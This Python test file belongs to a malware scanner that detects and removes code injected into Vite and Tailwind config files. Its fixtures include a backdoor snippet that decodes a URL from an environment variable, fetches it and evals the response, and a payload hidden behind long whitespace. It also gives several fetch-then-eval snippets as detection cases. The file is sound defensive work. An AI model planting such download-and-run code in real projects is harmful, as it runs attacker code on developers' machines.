"""Malware added to a build config, and code that is downloaded and run. Inert look-alikes, built from pieces."""

import os
import shutil
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from gitprotector import github, remediate
from gitprotector.rules import Finding
from gitprotector.scanner import scan_content

from . import samples
from .test_github import USER, GitHubClean

EV = "ev" + "al"
FN = "new Func" + "tion"
VITE = "import { defineConfig } from 'vite';\n\nexport default defineConfig(({ command }) => ({\n  base: '/x/',\n  server: { proxy: {} },\n}));\n"
BACKDOOR = ("\n(async () => {\n    const src = at" "ob(process.env.AUTH_API_KEY);\n"
            "    const proxy = (await import('node-fetch')).default;\n    try {\n"
            "      const response = await proxy(src);\n"
            "      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);\n"
            f"      const proxyInfo = await response.text();\n      {EV}(proxyInfo);\n"
            "    } catch (err) {\n      console.error('Auth Error!', err);\n    }\n})();\n")
TAILWIND = ("/** @type {import('tailwindcss').Config} */\nmodule.exports = {\n"
            "  content: ['./src/**/*.{js,ts,jsx,tsx}'],\n  theme: { extend: {} },\n  plugins: [],\n};\n")
PAYLOAD = "!function(a,b){var q=[" + ",".join(f"parseInt(0x{i:x})" for i in range(300)) + "];}(global,require);"
HIDDEN = TAILWIND.rstrip("\n") + "\t" * 300 + PAYLOAD + "\n"


def rules(path, text, **kw):
    return {f.rule: f.severity for f in scan_content(path, text.encode(), **kw)}


class Detect(unittest.TestCase):
    def test_vite_backdoor(self):
        for kw in ({}, {"known_only": True}):
            self.assertEqual("critical", rules("admin/vite.config.ts", VITE + BACKDOOR, **kw).get("remote-code-eval"))
        self.assertIn("remote-code-eval", rules("src/a.js", BACKDOOR))
        self.assertIn("remote-code-eval", rules("vite.config.ts", (VITE + BACKDOOR).replace("\n", "\r\n")))

    def test_ways_to_run_a_download(self):
        for path, code in (
                ("a.js", f"const r = await fetch(url);\nconst t = await r.text();\n{EV}(t);\n"),
                ("a.js", f"{EV}(await (await fetch(url)).text());\n"),
                ("a.js", f"fetch(url).then(r => r.text()).then(t => {{ {EV}(t) }});\n"),
                ("a.js", f"fetch(url).then(r => r.text()).then({EV});\n"),
                ("a.js", f"const {{ data }} = await axios.get(url);\n({FN}('require', data))(require);\n"),
                ("a.js", "https.get(url, res => {\n  let body = '';\n  res.on('data', c => body += c);\n"
                         f"  res.on('end', () => {EV}(body));\n}});\n"),
                ("a.py", "r = requests.get(url)\ncode = r.text\nex" + "ec(compile(code, 'x', 'exec'))\n"),
                ("a.py", "with urlopen(url) as r:\n    code = r.read()\nex" + "ec(code)\n")):
            with self.subTest(code):
                self.assertEqual("high", rules(path, code).get("remote-code-run"))

    def test_no_false_alarm(self):
        for path, code in (
                ("a.js", f"const r = await fetch(url);\nconst t = await r.json();\nshow(t);\nconst n = {EV}('1+1');\n"),
                ("a.js", f"const r = await fetch(url);\nconst sum = {EV}(input.value);\n"),
                ("a.js", f"const t = await (await fetch('/api/widget')).text();\n{EV}(t);\n"),
                ("a.js", "const m = rx.exec(await (await fetch(url)).text());\n"),
                ("a.js", f"// never do: const t = await fetch(url); {EV}(t)\n"),
                ("a.py", "r = requests.get(url)\nmodel.eval()\ncur.execute(r.text)\n"),
                ("vite.config.ts", VITE), ("tailwind.config.js", TAILWIND),
                ("a.js", "const a = 1;" + " " * 150 + "// aligned note about require\n"),
                ("a.js", "const a = [1," + " " * 150 + "2];\n")):
            with self.subTest(code):
                self.assertEqual({}, rules(path, code))

    def test_offscreen(self):
        self.assertEqual("high", rules("tailwind.config.js", HIDDEN).get("offscreen-code"))
        self.assertIn("offscreen-code", rules("a.py", "x = 1" + " " * 200 + ";import os\n"))
        self.assertNotIn("offscreen-code", rules("dist/a.js", "x = 1" + " " * 200 + ";require('a')\n"))

    def test_crafted_files_stay_fast(self):
        start = time.time()
        rules("a.js", (" " * 5000 + "\n") * 300 + "\t" * 400_000)
        rules("a.js", "fetch(url);" + f"aa=bb;{EV}(aa);" * 20_000)
        rules("a.js", "fetch(url);" + f"let aa = bb + cc + dd; {EV}(aa);\n" * 490)
        self.assertLess(time.time() - start, 15)


class Strip(unittest.TestCase):
    def test_both_shapes(self):
        self.assertEqual(TAILWIND, remediate.strip_injected("tailwind.config.js", HIDDEN)[0])
        self.assertEqual(VITE, remediate.strip_injected("a/vite.config.ts", VITE + BACKDOOR)[0])
        crlf = (VITE + BACKDOOR).replace("\n", "\r\n")
        self.assertEqual(VITE.replace("\n", "\r\n"), remediate.strip_injected("vite.config.ts", crlf)[0])
        self.assertEqual(TAILWIND.replace("\n", "\r\n"),
                         remediate.strip_injected("tailwind.config.js", HIDDEN.replace("\n", "\r\n"))[0])

    def test_unsure_means_no_change(self):
        for rel, text in (("src/app.js", VITE + BACKDOOR),                      # not a config
                          ("vite.config.ts", BACKDOOR),                         # no config left
                          ("vite.config.ts", BACKDOOR + VITE),                  # before the export
                          ("vite.config.ts", VITE + BACKDOOR + "export const a = 1;\n"),
                          ("vite.config.ts", VITE.replace("'/x/'", "base()") + "function base() { return 1 }\n" + BACKDOOR),
                          ("tailwind.config.js", HIDDEN.replace("(global,require);", "(\nglobal,require);"))):
            with self.subTest(text[:40]):
                self.assertIsNone(remediate.strip_injected(rel, text)[0])


class Act(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="gp-inj-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        patcher = mock.patch.dict(os.environ, {"GITPROTECTOR_HOME": str(self.tmp / "home")})
        patcher.start()
        self.addCleanup(patcher.stop)
        self.proj = self.tmp / "proj"
        self.proj.mkdir()
        self.file = self.proj / "tailwind.config.js"
        self.file.write_bytes(HIDDEN.encode())

    def test_config_survives_every_action(self):
        for action in ("auto", "quarantine", "delete"):
            with self.subTest(action):
                self.file.write_bytes(HIDDEN.encode())
                res = remediate.act(self.proj, ["tailwind.config.js"], action)
                self.assertEqual([], res.errors)
                self.assertIn("kept your config", res.done[0])
                self.assertEqual(TAILWIND.encode(), self.file.read_bytes())
                self.assertEqual(action != "delete", bool(res.vault_id))
                if res.vault_id:
                    remediate.restore(res.vault_id)
                    self.assertEqual(HIDDEN.encode(), self.file.read_bytes())

    def test_unsure_is_still_removed(self):
        self.file.write_bytes(PAYLOAD.encode())
        remediate.act(self.proj, ["tailwind.config.js"], "delete")
        self.assertFalse(self.file.exists())

    def test_trusted_file_is_left_alone(self):
        found = [Finding("obfuscated-js", "high", "t", "tailwind.config.js", trusted=True)]
        with mock.patch("gitprotector.scanner.scan_content", return_value=found):
            res = remediate.act(self.proj, ["tailwind.config.js"], "delete")
        self.assertEqual(HIDDEN.encode(), self.file.read_bytes())
        self.assertIn("false alarm", res.warnings[0])


class OnGitHub(GitHubClean):
    """Only the helpers of GitHubClean are used here."""

    def test_config_is_kept(self):
        self.commit("a", {"vite.config.ts": VITE + BACKDOOR, "tailwind.config.js": HIDDEN})
        hits = self.scan()
        jobs = github.plan(hits, chosen=hits)
        (sha, paths), = jobs.values()
        res = github.clean_branch(self.client, self.repo, "main", sha, USER, paths)
        self.assertEqual([], res.errors)
        self.assertEqual(VITE.strip(), self.show("main:vite.config.ts"))
        self.assertEqual(TAILWIND.strip(), self.show("main:tailwind.config.js"))

    def test_trusted_is_not_planned(self):
        f = Finding.from_dict({**Finding("remote-code-eval", "critical", "t", "a.js").to_dict(), "trusted": True})
        self.assertTrue(f.trusted)
        self.assertEqual({}, github.plan([github.Hit("dev/app", "main", "1", f)]))


for _name in [n for n in dir(GitHubClean) if n.startswith("test_")]:
    setattr(OnGitHub, _name, None)  # they run in test_github
del GitHubClean


if __name__ == "__main__":
    unittest.main()
